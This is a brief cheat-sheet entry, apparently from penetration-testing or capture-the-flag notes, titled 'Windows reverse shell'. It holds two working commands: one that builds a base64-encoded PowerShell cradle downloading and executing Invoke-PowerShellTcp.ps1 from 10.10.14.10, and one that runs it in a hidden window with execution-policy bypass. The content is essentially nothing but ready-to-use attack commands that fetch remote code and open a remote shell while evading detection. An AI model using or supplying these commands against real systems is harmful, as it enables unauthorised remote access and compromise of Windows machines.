Windows reverse shell

`printf 'iex ((new-object net.webclient).downloadstring("http://10.10.14.10/Invoke-PowerShellTcp.ps1"))' | iconv -f UTF-8 -t UTF-16LE | base64 -w0`
`powershell -w hidden -ep bypass -enc <base64 output from previous command>`
